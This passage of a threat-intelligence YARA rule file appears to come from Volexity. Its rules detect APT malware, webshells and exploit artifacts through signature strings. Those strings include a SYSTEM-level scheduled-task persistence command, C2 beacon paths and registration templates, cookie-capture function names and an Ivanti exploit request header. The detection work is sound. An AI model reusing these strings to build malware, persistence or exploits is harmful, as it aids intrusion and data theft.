		logic_hash = "dd0b957bc2a61ddebd392b86b35bae8c1052a285fa31ccd700e580c2ad9cce59"
		score = 75
		quality = 80
		tags = "VERDANTBAMBOO, AGENTPSD, MEMORY"
		os = "all"
		os_arch = "all"
		scan_context = "memory"
		severity = "critical"
		report1 = "TIB-20251104"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 12297
		version = 5

	strings:
		$s1 = "g_strPhpUrl" ascii
		$s2 = "g_nSleepMinits" ascii
		$s3 = "g_nDuringTime" ascii
		$func1 = "startwork" ascii
		$func2 = "ifrunning" ascii
		$func3 = "getsysinfo" ascii
		$func4 = "getcmdfromweb" ascii
		$func5 = "ParseCmdFromResponse" ascii
		$func6 = "PostDataToServer" ascii
		$func7 = "DealWithBuildinCommand" ascii
		$func8 = "PostBuildinResultToWeb" ascii

	condition:
		2 of ( $s* ) or 4 of ( $func* )
}

rule VOLEXITY_Apt_Malware_Any_Brickstorm_Rust : VERDANTBAMBOO BRICKSTORM FILE
{
	meta:
		description = "Detects Rust variants of the BRICKSTORM malware."
		author = "threatintel@volexity.com"
		id = "b85ec85f-f590-5c1a-a5f9-107074b0e2a8"
		date = "2026-02-24"
		modified = "2026-02-24"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-06-04 VerdantBamboo/rules.yar#L173-L202"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "45313a6745803a7f57ff35f5397fdf117eaec008a76417e6e2ac8a6280f7d830"
		logic_hash = "5f83f26188b7a8cab4bd548609c503371a18967342bd8dd6dede8e7a047e9508"
		score = 75
		quality = 80
		tags = "VERDANTBAMBOO, BRICKSTORM, FILE"
		os = "linux"
		os_arch = "all"
		scan_context = "file"
		severity = "high"
		report1 = "MAR-20260224"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 12816
		version = 2

	strings:
		$package1 = "Yamux"
		$package2 = "/lib.rs"
		$str1 = "/opt/vmware/bin/vmisupport"
		$str2 = "Socks5CmdNotSupported"
		$str3 = "/dev/ptmx"
		$str4 = "8tr9y8e4df1h6515fthderth"

	condition:
		all of ( $package* ) and 3 of ( $str* )
}

rule VOLEXITY_Apt_Webshell_Java_Orangetail_B : UTA0533 ORANGETAIL FILE MEMORY
{
	meta:
		description = "Detection for the accept logic of ORANGETAIL, a custom Java webshell used by UTA0533."
		author = "threatintel@volexity.com"
		id = "e9f19175-ea33-5eea-8663-91fc805306bb"
		date = "2026-07-06"
		modified = "2026-07-14"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-07-17 SonicWall/rules.yar#L1-L25"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "1e1e68bbb899450a57274a8b12082ed4e2040a2aae77014f20431689d2b4edee"
		hash = "ea9154e374e4f77bc2cf54282e23543573980342a85bc888cb23f20b8bbba081"
		logic_hash = "e5ed25fb820dc4a18c374936c36d4321e2aba72d8b640cdb0d81abd764786918"
		score = 75
		quality = 80
		tags = "UTA0533, ORANGETAIL, FILE, MEMORY"
		os = "all"
		os_arch = "all"
		scan_context = "file,memory"
		severity = "critical"
		report1 = "TIB-20260714B"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 13240
		version = 6

	strings:
		$s1 = ".equals($1.getHeader(\"User-Agent\"))) {  javax.servlet.jsp.JspFactory" ascii
		$s2 = " $2.setStatus(404);  $2.setContentLength(0);  $2.flushBuffer();  return;" ascii

	condition:
		all of them
}

rule VOLEXITY_Apt_Webshell_Java_Orangetail : UTA0533 ORANGETAIL FILE MEMORY
{
	meta:
		description = "Detection for ORANGETAIL, a custom Java webshell used by UTA0533."
		author = "threatintel@volexity.com"
		id = "5bbffb5f-0917-57e4-a7d4-f5c770b5d253"
		date = "2026-07-06"
		modified = "2026-07-14"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-07-17 SonicWall/rules.yar#L26-L53"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "ea9154e374e4f77bc2cf54282e23543573980342a85bc888cb23f20b8bbba081"
		logic_hash = "1a495df2bc13b1c2c61315d76d66b150452b923afa5847121429fa8ae9788a7b"
		score = 75
		quality = 80
		tags = "UTA0533, ORANGETAIL, FILE, MEMORY"
		os = "all"
		os_arch = "all"
		scan_context = "file,memory"
		severity = "critical"
		report1 = "TIB-20260714B"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 13239
		version = 5

	strings:
		$s1 = "agentmain called args="
		$s2 = "tryInject="
		$s3 = "agentmain ex:"
		$s4 = "javassist="
		$s5 = "tryInject exception"
		$s6 = "found loaded class:"

	condition:
		4 of ( $s* )
}

rule VOLEXITY_Apt_Malware_Any_Uta0533_Ua : UTA0533 FILE MEMORY
{
	meta:
		description = "Identify any blob containing a bogus user-agent used in different components of an attack attributed to UTA0533."
		author = "threatintel@volexity.com"
		id = "c13dafb2-b2c3-5988-91dd-0345ef60086c"
		date = "2026-07-06"
		modified = "2026-07-14"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-07-17 SonicWall/rules.yar#L54-L76"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "8c470301dcb7278f73e622f1950073567b34011c64b60cdfbb0f89803923a5a3"
		logic_hash = "d4c0322080e853f5c5d495af05d43eaf3d375af6905e795cef718dec639a7092"
		score = 75
		quality = 80
		tags = "UTA0533, FILE, MEMORY"
		os = "all"
		os_arch = "all"
		scan_context = "file,memory"
		severity = "critical"
		report1 = "TIB-20260714B"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 13237
		version = 3

	strings:
		$s1 = "Mozilla/6.0 (Windows NT 11.0; Win64; x64) AppleWebKit/1537.136 (KHTML, like Gecko) Chrome/149.0.0.1 Safari/1537.136" ascii

	condition:
		$s1
}

rule VOLEXITY_Apt_Malware_Python_Knuckleball : UTA0533 KNUCKLEBALL FILE MEMORY
{
	meta:
		description = "Detects KNUCKLEBALL, a python based injector malware, using string patterns."
		author = "threatintel@volexity.com"
		id = "bceaee99-902b-5e0d-a8e6-f9909fcd3334"
		date = "2026-07-06"
		modified = "2026-07-14"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-07-17 SonicWall/rules.yar#L77-L109"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "8c470301dcb7278f73e622f1950073567b34011c64b60cdfbb0f89803923a5a3"
		logic_hash = "306b5e0cc66af163c1dea29f8c55f0dbb396ddcefb63f22d62601d7cf1ea839d"
		score = 75
		quality = 80
		tags = "UTA0533, KNUCKLEBALL, FILE, MEMORY"
		os = "linux"
		os_arch = "all"
		scan_context = "file,memory"
		severity = "high"
		report1 = "TIB-20260714B"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 13233
		version = 5

	strings:
		$s1 = "/tmp/.java_pid{pid}" ascii
		$s2 = "/tmp/.attach_pid{pid}" ascii
		$s3 = "timeout waiting for JVMTI attach socket" ascii
		$s4 = "workplace.startup.CommandStartup" ascii
		$s5 = "/var/run/control.unit.sock" ascii
		$func1 = "unit_put(" ascii
		$func2 = "check_gate(" ascii
		$func3 = "inject_jar(" ascii
		$func4 = "find_wp_pid(" ascii

	condition:
		2 of ( $s* ) or 3 of ( $func* )
}

rule VOLEXITY_Apt_Malware_Win_Headache : HEADACHE STORMBAMBOO FILE MEMORY
{
	meta:
		description = "Detection for a downloader malware family used by STORMBAMBOO."
		author = "threatintel@volexity.com"
		id = "c3bff427-a5fe-51c7-98d0-df9572a8bd66"
		date = "2026-03-26"
		modified = "2026-09-17"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-12-10 StormBamboo/rules.yar#L40-L68"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "c6c58005c9c4652a56de670c1239c919e58c759e26245ba86a044a5e9f5f911f"
		logic_hash = "df45b4e8b5ddcf8e02d0dc3548786adee84bf5d65068765998cc253cd9112fb1"
		score = 75
		quality = 80
		tags = "HEADACHE, STORMBAMBOO, FILE, MEMORY"
		os = "win"
		os_arch = "all"
		scan_context = "file,memory"
		severity = "critical"
		report2 = "TIB-20260921"
		report1 = "TIB-20260528"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 12916
		version = 2

	strings:
		$s0 = "[*] QueryInterface call failed for IExecAction: %08x" wide
		$s1 = "[*] set command failed %08x" wide
		$s2 = "[*] RegisteredTask failed %08x" wide
		$s3 = "[*] CoInitializeEx failed %08x" wide
		$s4 = "%4d-%02d-%02dT10:00:00" wide
		$s5 = "Check User Clip Server" wide

	condition:
		3 of ( $s* )
}

rule VOLEXITY_Apt_Malware_Win_Nightdoor_Dll_A : NIGHTDOOR STORMBAMBOO FILE
{
	meta:
		description = "Detects NIGHTDOOR related DLL based on strings present in the DLL."
		author = "threatintel@volexity.com"
		id = "6cd837a6-8cfd-5ea4-8cd6-a8c97bf3f51f"
		date = "2024-09-18"
		modified = "2026-07-31"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-12-10 StormBamboo/rules.yar#L196-L224"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "49e2457135cfddd11d2cbf51e1f1e88ca62ac2312c314652b8e7097a589945ec"
		logic_hash = "40a0a350ee09a7aa216a84999757bcad24a3db58b758eb3ee519215f3d9d817a"
		score = 75
		quality = 80
		tags = "NIGHTDOOR, STORMBAMBOO, FILE"
		os = "win"
		os_arch = "all"
		scan_context = "file"
		severity = "critical"
		report1 = "TIB-20260731"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 11038
		version = 1

	strings:
		$s1 = "Regular output: " ascii wide
		$s2 = "Log output" ascii wide
		$s3 = "tokens.dat" ascii wide
		$s4 = "status.dat" ascii wide
		$s5 = "%s \"%s\",%s %s" ascii wide
		$s6 = "BypassUAC2" ascii wide
		$s7 = "LoadMainCode" ascii wide

	condition:
		4 of them
}

rule VOLEXITY_Apt_Malware_Win_Nightdoor_B : NIGHTDOOR STORMBAMBOO FILE
{
	meta:
		description = "Detects NIGHTDOOR malware based on DAT and CFG files referenced in the strings."
		author = "threatintel@volexity.com"
		id = "6763ee0d-d581-5f43-966a-17bca4e3ad38"
		date = "2024-09-17"
		modified = "2026-07-31"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-12-10 StormBamboo/rules.yar#L225-L262"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "b2c660e9fd4c3e8713f185db3a0eacfb99506b04fd796f8b0ec845e1b40deafb"
		logic_hash = "c372eea0761558a32859dbcfddb40e3e861e199484ffb16e8fa3fa8167496723"
		score = 75
		quality = 80
		tags = "NIGHTDOOR, STORMBAMBOO, FILE"
		os = "win"
		os_arch = "all"
		scan_context = "file"
		severity = "critical"
		report1 = "TIB-20260731"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 11037
		version = 2

	strings:
		$s1 = "system.dat" wide fullword
		$s2 = "winerr.dat" wide fullword
		$s3 = "memory.dat" wide fullword
		$s4 = "load.dat" wide fullword
		$s5 = "net.dat" wide fullword
		$s6 = "\\green.tmp" wide
		$c1 = "afd.cfg" wide
		$c2 = "rapid.cfg" wide
		$c3 = "winserver.cfg" wide
		$c4 = "winscreen.cfg" wide
		$c5 = "once.cfg" wide
		$m = "Global\\C099A505-9AF6-4C50-AAFB-58C1DCAFA47B" wide

	condition:
		4 of ( $s* ) or 4 of ( $c* ) or $m
}

rule VOLEXITY_Apt_Malware_Win_Nightdoor_Dll : NIGHTDOOR STORMBAMBOO FILE
{
	meta:
		description = "Detects NIGHTDOOR related DLL based on strings present in the DLL."
		author = "threatintel@volexity.com"
		id = "ad4990d7-17d7-5934-b357-71ce14c80e74"
		date = "2024-09-17"
		modified = "2026-07-31"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-12-10 StormBamboo/rules.yar#L263-L288"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "9766877a0fb6770d0f2faf2469dc513ceeecf26db3fe88717820fdb9ce2487ba"
		logic_hash = "89d35ad2afa3d21f7396f175504c1458101768d4a906c4a2ab1a62d0625e951b"
		score = 75
		quality = 80
		tags = "NIGHTDOOR, STORMBAMBOO, FILE"
		os = "win"
		os_arch = "all"
		scan_context = "file"
		severity = "critical"
		report1 = "TIB-20260731"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 11036
		version = 1

	strings:
		$s1 = "schtasks /Create /RU SYSTEM /SC ONSTART /TR" ascii wide
		$s2 = "C:\\ProgramData\\Intel\\iusbmon.exe" ascii wide
		$s3 = "(=^..^=)" ascii wide
		$s4 = "201ef99a-7fa0-444c-9399-19ba84f12a1a" ascii wide

	condition:
		3 of them
}

rule VOLEXITY_Apt_Malware_Win_Nightdoor_A : NIGHTDOOR STORMBAMBOO FILE
{
	meta:
		description = "Detects NIGHTDOOR malware based on strings present in the malware."
		author = "threatintel@volexity.com"
		id = "e42f0c6a-91f2-58a5-952b-add2a86c03b2"
		date = "2024-09-17"
		modified = "2026-07-31"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-12-10 StormBamboo/rules.yar#L289-L315"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "b2c660e9fd4c3e8713f185db3a0eacfb99506b04fd796f8b0ec845e1b40deafb"
		logic_hash = "5286491e1d6a6d7aaed92d08754ff372b12617d5cf86af23479ac6037d7fe9db"
		score = 75
		quality = 80
		tags = "NIGHTDOOR, STORMBAMBOO, FILE"
		os = "win"
		os_arch = "all"
		scan_context = "file"
		severity = "critical"
		report1 = "TIB-20260731"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 11035
		version = 1

	strings:
		$s1 = "/reqfilelist" ascii wide
		$s2 = "/reqfileupload" ascii wide
		$s3 = "/reqfileoffset" ascii wide
		$s4 = "/reqfiledownload" ascii wide
		$s5 = "/reqdeletefile" ascii wide

	condition:
		all of them
}

rule VOLEXITY_Apt_Malware_Win_Nightdoor : NIGHTDOOR STORMBAMBOO FILE MEMORY
{
	meta:
		description = "Detects the Nightdoor malware used by StormBamboo."
		author = "threatintel@volexity.com"
		id = "c36f675a-091e-591d-94df-85cb302dc574"
		date = "2024-07-24"
		modified = "2026-07-31"
		reference = "https://www.welivesecurity.com/en/eset-research/evasive-panda-leverages-monlam-festival-target-tibetans/"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-12-10 StormBamboo/rules.yar#L316-L344"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "5c52e41090cdd13e0bfa7ec11c283f5051347ba02c9868b4fddfd9c3fc452191"
		logic_hash = "1ee021bb8590dd781bd24357001e6ffa21327354f16c77e82660ed5eb680cb72"
		score = 75
		quality = 80
		tags = "NIGHTDOOR, STORMBAMBOO, FILE, MEMORY"
		os = "win"
		os_arch = "all"
		scan_context = "file,memory"
		severity = "critical"
		report1 = "TIB-20260731"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 10839
		version = 1

	strings:
		$pdb1 = "\\SZFKClient"
		$pdb2 = "\\NetMM.pdb"
		$str1 = "[ BAD  ]" wide
		$str2 = "is 0000-1111" wide

	condition:
		any of ( $pdb* ) or all of ( $str* )
}

rule VOLEXITY_Apt_Malware_Linux_Darkdrop : DARKDROP STORMBAMBOO FILE MEMORY
{
	meta:
		description = "Detects the DARKDROP Linux sample based on strings present in the malware."
		author = "threatintel@volexity.com"
		id = "001efc2c-ced3-5128-ac54-dbe49b023e0d"
		date = "2024-03-05"
		modified = "2026-07-13"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-12-10 StormBamboo/rules.yar#L346-L376"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "443b19f0db47af6c1c2df3b9806f70e071b35f0295eb8097f4ea2ed3a24d05f6"
		logic_hash = "a9a45b29c00e3fafada1cbe95de224203d5f6f8c6aed3080089927277ae9b5d0"
		score = 75
		quality = 80
		tags = "DARKDROP, STORMBAMBOO, FILE, MEMORY"
		os = "linux"
		os_arch = "all"
		scan_context = "file,memory"
		severity = "critical"
		report1 = "MAR-20260721"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 10301
		version = 4

	strings:
		$str1 = "\x00WATERDROP\x00"
		$str2 = "\x00DARKWOODS"
		$file1 = "/sunspls"
		$file2 = "/sunspnes"
		$file3 = "/lsxxxssswwdd11vv"
		$file4 = "/mainpasteheader"
		$file5 = "/recoverpasteheader"

	condition:
		all of ( $str* ) or 3 of ( $file* )
}

rule VOLEXITY_Apt_Malware_Win_CLEANGULP_Memoryonly : CLEANGULP MEMORY
{
	meta:
		description = "CLEANGULP: Detects decoded runtime strings associated with command-and-control, tasking, and persistence."
		author = "threatintel@volexity.com"
		id = "e1c0e877-2d11-567c-8e9f-c40ef9d8f784"
		date = "2026-09-16"
		modified = "2026-09-16"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-09-21 Chrome-part-2/rules.yar#L1-L29"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		logic_hash = "dd65a0a286689427b296b4468147231e9ff17aa2ba1e6ce582f53db50b5b543f"
		score = 75
		quality = 80
		tags = "CLEANGULP, MEMORY"
		os = "win"
		os_arch = "all"
		scan_context = "memory"
		severity = "high"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 13450
		version = 1

	strings:
		$protocol_pre_register = "%s/beacon/pre-register" ascii
		$protocol_register = "%s/beacon/register" ascii
		$protocol_registration = "{\"uuid\":\"%s\",\"username\":\"%s\",\"computer\":\"%s\",\"internal_ip\":\"%s\",\"process\":\"%s\",\"pid\":%d,\"arch\":\"%s\",\"is_admin\":%s}" ascii
		$protocol_file_transfer = "{\"task_id\":\"%s\",\"filename\":\"%s\",\"data\":\"%s\",\"size\":%ld,\"chunk\":%d,\"total_chunks\":%d,\"file_transfer\":true}" ascii
		$capability_help = "Available: shell, ps, ls, upload, download, sleep, exit, help, bof" ascii
		$capability_upload = "[-] Usage: upload <server_filename>:<target_path>" ascii
		$capability_bof = "[-] Usage: bof <encoded_bof>:<encoded_args>" ascii

	condition:
		2 of ( $protocol* ) or 2 of ( $capability* )
}

rule VOLEXITY_Exploit_Log_Ivanti_Rce : CVE_2026_104935 FILE MEMORY
{
	meta:
		description = "Identifies files or memory regions containing request headers matching RCE vulnerability for Ivanti."
		author = "threatintel@volexity.com"
		id = "f1866c63-bb33-5747-b50c-c6111e44de2b"
		date = "2026-10-12"
		modified = "2026-10-12"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-10-13 Ivanti/rules.yar#L1-L22"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		logic_hash = "4b17ac31a7e824bae5ef33a5fb16142764193e151348cbaa0cccda3fe2c09850"
		score = 75
		quality = 80
		tags = "CVE_2026_104935, FILE, MEMORY"
		os = "linux"
		os_arch = "all"
		scan_context = "file,memory"
		severity = "critical"
		report1 = "TIB-20261012"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 13503
		version = 1

	strings:
		$s1 = "X-DSCGI-PATH: /home/webserver/htdocs/dana/fb/smb/wu.cgi" ascii

	condition:
		$s1
}

rule VOLEXITY_Exploit_Py_Ivanti_Oct26 : CVE_2026_104935 UTA0576 MEMORY
{
	meta:
		description = "Detection for EoP vuln implementation in Python used by UTA0576."
		author = "threatintel@volexity.com"
		id = "de9fa239-09db-5851-af56-74a616c3a57a"
		date = "2026-10-10"
		modified = "2026-10-12"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-10-13 Ivanti/rules.yar#L24-L51"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "25b95f47359c327e3a5ae5ac5cd147f8d9afd98092faf136822ee287e25e3dc8"
		logic_hash = "051f0d737a70836f27f4333f647d91572fc327be219c8dcbe5b62b0042b81312"
		score = 75
		quality = 80
		tags = "CVE_2026_104935, UTA0576, MEMORY"
		os = "linux"
		os_arch = "all"
		scan_context = "memory"
		severity = "critical"
		report1 = "TIB-20261012"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 13500
		version = 3

	strings:
		$magic1 = "target dsinvoked broker is busy; stop retries and clear its current child" ascii
		$magic2 = "PATCH_LOCATOR arch=%s offset=%s sha256=%s encoding=%s open=%s call=%s evidence=%s"
		$pycombo1 = "import os,socket,time,_frozen_importlib_external as ie"
		$pycombo2 = "def say(*x): print(*x,flush=True)"

	condition:
		any of ( $magic* ) or all of ( $pycombo* )
}

rule VOLEXITY_Apt_Malware_Js_Longtale : LONGTALE JUNGLEBAMBOO FILE MEMORY
{
	meta:
		description = "Detection for LONGTALE, a chrome extension malware."
		author = "threatintel@volexity.com"
		id = "b97eaf48-8c4e-5fea-af7c-d1f559d334af"
		date = "2026-09-08"
		modified = "2026-09-08"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-09-09 Chrome/rules.yar#L1-L37"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "5eb5645511b00e4f4d73125654eeb3a3930fcf09c65685dc7f03f725331492e3"
		logic_hash = "194266bc6710943a421f1e3a65cf5345b061edd3777a9f555fa435fef41e7baa"
		score = 75
		quality = 80
		tags = "LONGTALE, JUNGLEBAMBOO, FILE, MEMORY"
		os = "all"
		os_arch = "all"
		scan_context = "file,memory"
		severity = "critical"
		report1 = "TIB-20260908B"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 13428
		version = 2

	strings:
		$f1 = "getPublicIP" ascii
		$f2 = "captureCookies" ascii
		$f3 = "recordFetch" ascii
		$f4 = "injectRecorder" ascii
		$f5 = "captureVisibleTab" ascii
		$f6 = "buildIngestPayload" ascii
		$case1 = "SET_KEYWORDS"
		$case2 = "GET_KEYWORDS"
		$case3 = "SCREENSHOT_NOW"
		$case4 = "FETCH_HISTORY"
		$case5 = "CAPTURE_STORAGE"
		$case6 = "CAPTURE_COOKIES"
		$case7 = "TOGGLE_RECORDING"

	condition:
		all of ( $f* ) or all of ( $case* )
}

rule VOLEXITY_Apt_Malware_Win_Superstomp : JUNGLEBAMBOO SUPERSTOMP FILE MEMORY
{
	meta:
		description = "Detection for the SUPERSTOMP malware used by JungleBamboo."
		author = "threatintel@volexity.com"
		id = "7719e855-70d7-56a9-9888-9d6f6a9afc2f"
		date = "2026-09-08"
		modified = "2026-09-08"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-09-09 Chrome/rules.yar#L38-L73"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "5eb5645511b00e4f4d73125654eeb3a3930fcf09c65685dc7f03f725331492e3"
		logic_hash = "b1e4c1f0bf614dae29ca534205792efe24605a2807e3a9c67f8c6e99aa153bfa"
		score = 75
		quality = 80
		tags = "JUNGLEBAMBOO, SUPERSTOMP, FILE, MEMORY"
		os = "win"
		os_arch = "all"
		scan_context = "file,memory"
		severity = "critical"
		report1 = "TIB-20260908B"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 13427
		version = 3

	strings:
		$stomp_ua = "stomp/1.0" wide
		$stomp_pem = "stomp_ext_key.pem" wide
		$stomp_spki = "stomp_ext_key.spki" wide
		$stomp_bak = "stomp.bak" wide
		$xor_key = { 5a c3 17 8e f0 2b 96 41 7d 0a e8 33 b5 64 1f da }
		$browser_secpref = "Secure Preferences" wide
		$browser_extsettings = "extensions.settings." ascii
		$browser_devmode = "extensions.ui.developer_mode" ascii
		$browser_taskkill = "cmd.exe /c taskkill /F /IM " wide
		$browser_restore = "--restore-last-session" wide

	condition:
		3 of ( $stomp* ) or $xor_key or all of ( $browser* )
}

rule VOLEXITY_Apt_Exploit_Js_V8_Renderer_Bug : CVE_2026_85046 FILE
{
	meta:
		description = "Detects variants of a V8 renderer exploit page used in a Chrome -> Win 0-day exploit campaign."
		author = "threatintel@volexity.com"
		id = "90d6e9c5-7b5b-5964-bea9-92acb9370d86"
		date = "2026-09-03"
		modified = "2026-09-09"
		reference = "https://github.com/volexity/threat-intel"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2026/2026-09-09 Chrome/rules.yar#L595-L649"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "7a52ff23949edee8faa61ce0def6dbca8b7e5943c54d23376cc190762ea3985c"
		logic_hash = "2ef670e2bdf82212aa3c81d74546eb929b6da92e9cf4c40fe9ddfd76107187ae"
		score = 75
		quality = 80
		tags = "CVE_2026_85046, FILE, FILE"
		os = "win"
		os_arch = "x64"
		scan_context = "file"
		severity = "high"
		report2 = "TIB-20260908"
		report1 = "TIB-20260908B"
		license = "See license at https://github.com/volexity/threat-intel/blob/main/LICENSE.txt"
		rule_id = 13418
		version = 6

	strings:
		$exploit_tier_up = "primitive tier-up failed" ascii
		$exploit_fake_object = "fakeobj/pivot failed" ascii
		$exploit_calibration = "calibration: no confusion" ascii
		$exploit_jump_table = "codeK verification failed: not a jump table" ascii
		$exploit_fixed_array = "entries not a FixedArray" ascii
		$wasm_try_table = "kExprTryTable" ascii
		$wasm_catch_no_ref = "kCatchNoRef" ascii
		$wasm_js_tag = "WebAssembly.JSTag" ascii
		$wasm_exception = "WebAssembly.Exception" ascii
		$wasm_instance_layout = "memory_bases_and_sizes" ascii
		$payload_container = "PAYLOADS_B64" ascii
		$payload_patcher = "applyRuntimePayloadPatches" ascii
		$payload_stage = "payload: staging " ascii
		$payload_command = "fillPpCmdline" ascii
		$payload_donor = "DONOR_ITERS" ascii
		$wrapper_bundle = "id=\"bundle-src\"" ascii
		$wrapper_worker = "id=\"worker-glue-src\"" ascii
		$wrapper_profile = "CVE_EXP_NO_D8_DRIVER" ascii

	condition:
		filesize < 5MB and 3 of ( $exploit_* ) and 3 of ( $wasm_* ) and 3 of ( $payload_* ) and 1 of ( $wrapper_* )
}

rule VOLEXITY_Apt_Win_Iconicstealer : UTA0040
{
	meta:
		description = "Detect the ICONICSTEALER malware family."
		author = "threatintel@volexity.com"
		id = "d7896506-6ce5-59b1-b24a-87ffdb2a5174"
		date = "2023-03-30"
		modified = "2023-03-30"
		reference = "https://www.reddit.com/r/crowdstrike/comments/125r3uu/20230329_situational_awareness_crowdstrike/"
		source_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/2023/2023-03-30 3CX/indicators/rules.yar#L51-L69"
		license_url = "https://github.com/volexity/threat-intel/blob/0cac0a16fff34618ee975e1dec0cf3c85741141d/LICENSE.txt"
		hash = "8ab3a5eaaf8c296080fadf56b265194681d7da5da7c02562953a4cb60e147423"
